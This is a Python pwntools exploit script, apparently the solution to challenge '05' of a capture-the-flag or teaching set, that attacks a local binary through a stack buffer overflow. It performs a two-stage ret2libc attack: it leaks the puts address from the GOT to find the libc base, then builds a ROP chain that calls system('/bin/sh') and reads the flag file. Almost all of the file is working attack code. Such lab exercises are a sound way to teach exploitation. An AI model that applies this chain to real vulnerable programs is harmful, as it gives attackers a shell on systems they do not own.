"""05 ret2libc: stage 1 leaks puts@GOT with puts() and returns to main; stage 2 calls system("/bin/sh")."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import ELF, ROP, p64, u64

elf, path, _ = chall("05")
show("protections", protections(elf))
off = buffer_offset(path)
libc = ELF(elf.libc.path, checksec=False)      # the libc this binary loads (here: the local system libc)
show("libc", elf.libc.path)
rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
show("pop rdi; ret", hex(pop_rdi))
step("Stage 1: puts(puts@GOT) then return to main")
_, io = start("05")
stage1 = b"A" * off + p64(pop_rdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.symbols["main"])
io.sendlineafter(b"story:\n", stage1)
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
show("leaked puts address", hex(leak))
libc.address = leak - libc.symbols["puts"]
show("libc base", hex(libc.address))
step("Stage 2: system('/bin/sh') with gadgets from libc")
lrop = ROP(libc)
lpop_rdi = lrop.find_gadget(["pop rdi", "ret"])[0]
binsh = next(libc.search(b"/bin/sh\x00"))
stage2 = b"A" * off + p64(ret) + p64(lpop_rdi) + p64(binsh) + p64(libc.symbols["system"])
io.sendlineafter(b"story:\n", stage2)
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
